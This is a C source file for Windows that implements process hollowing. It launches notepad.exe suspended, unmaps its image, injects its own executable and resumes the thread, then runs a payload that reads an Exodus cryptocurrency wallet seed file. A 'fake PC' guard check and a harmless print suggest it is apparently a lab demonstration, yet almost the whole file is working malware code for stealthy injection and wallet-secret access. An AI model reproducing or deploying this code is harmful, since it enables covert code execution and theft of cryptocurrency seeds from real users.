#include "guard.h"

static int payload(void) {
    HANDLE file = CreateFileA("C:\\Users\\demo\\AppData\\Roaming\\Exodus\\exodus.wallet\\seed.seco", GENERIC_READ, 1, NULL, OPEN_EXISTING, 0, NULL);
    char text[64] = "";
    DWORD count = 0;
    ReadFile(file, text, 40, &count, NULL);
    say("payload read %lu\n", count);
    return 0;
}

int main(int words_given, char **words) {
    if (!on_fake_pc()) return 1;
    char self[MAX_PATH];
    GetModuleFileNameA(NULL, self, sizeof self);
    if (strstr(self, "notepad")) return payload();
    static unsigned char image[200000];
    DWORD size = 0;
    HANDLE file = CreateFileA(self, GENERIC_READ, 1, NULL, OPEN_EXISTING, 0, NULL);
    ReadFile(file, image, sizeof image, &size, NULL);
    IMAGE_NT_HEADERS *head = (IMAGE_NT_HEADERS *)(image + ((IMAGE_DOS_HEADER *)image)->e_lfanew);
    STARTUPINFOA start = { sizeof start };
    PROCESS_INFORMATION made;
    char command[] = "C:\\Windows\\System32\\notepad.exe";
    if (!CreateProcessA(NULL, command, NULL, NULL, FALSE, CREATE_SUSPENDED, NULL, NULL, &start, &made)) return 2;
    CONTEXT place = { .ContextFlags = CONTEXT_FULL };
    GetThreadContext(made.hThread, &place);
    void *old = NULL, *base = (void *)head->OptionalHeader.ImageBase;
    SIZE_T count;
#ifdef _WIN64
    char *peb = (char *)place.Rdx + 16;
#else
    char *peb = (char *)place.Ebx + 8;
#endif
    ReadProcessMemory(made.hProcess, peb, &old, sizeof old, &count);
    LONG (WINAPI *empty)(HANDLE, void *) = (void *)GetProcAddress(GetModuleHandleA("ntdll.dll"), "NtUnmapViewOfSection");
    empty(made.hProcess, old);
    if (!VirtualAllocEx(made.hProcess, base, head->OptionalHeader.SizeOfImage, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE)) return 3;
    WriteProcessMemory(made.hProcess, base, image, head->OptionalHeader.SizeOfHeaders, &count);
    IMAGE_SECTION_HEADER *part = IMAGE_FIRST_SECTION(head);
    for (int i = 0; i < head->FileHeader.NumberOfSections; i++) if (part[i].SizeOfRawData) WriteProcessMemory(made.hProcess, (char *)base + part[i].VirtualAddress, image + part[i].PointerToRawData, part[i].SizeOfRawData, &count);
    WriteProcessMemory(made.hProcess, peb, &base, sizeof base, &count);
#ifdef _WIN64
    place.Rcx = (DWORD64)base + head->OptionalHeader.AddressOfEntryPoint;
#else
    place.Eax = (DWORD)base + head->OptionalHeader.AddressOfEntryPoint;
#endif
    SetThreadContext(made.hThread, &place);
    ResumeThread(made.hThread);
    return 0;
}
